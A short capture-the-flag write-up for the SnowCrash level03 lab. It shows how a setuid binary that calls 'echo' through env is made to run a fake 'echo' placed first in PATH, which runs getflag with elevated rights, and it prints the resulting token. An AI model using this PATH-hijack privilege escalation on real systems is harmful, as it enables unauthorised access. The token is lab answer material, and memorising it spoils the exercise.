$ ls -la
-rwsr-sr-x 1 flag03  level03 8627 Mar  5  2016 level03

$ file level03
(binary file with setuid setgid)

$ ./level03
Exploit me

-> strings:
$ strings level03 | grep "Exploit me"
/usr/bin/env echo Exploit me
level03@SnowCrash:~$

Create a simple file named "echo" and make it execute /bin/getflag when call. Due to permissions restrictons, we will create it in /tmp:
$ cd /tmp
$ echo '/bin/getflag' > echo
$ chmod 777 echo
$ ls -l echo
-rwxrwxrwx 1 level03 level03 13 Mar 11 23:37 echo

Go back to level03 home folder then add /tmp to the variable env $PATH
$ export PATH=/tmp:$PATH
$ printenv | grep "PATH"
PATH=/tmp:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games

re-exec:
$ ./level03
Check flag.Here is your token : qi0maab88jeaj46qoumi7maus
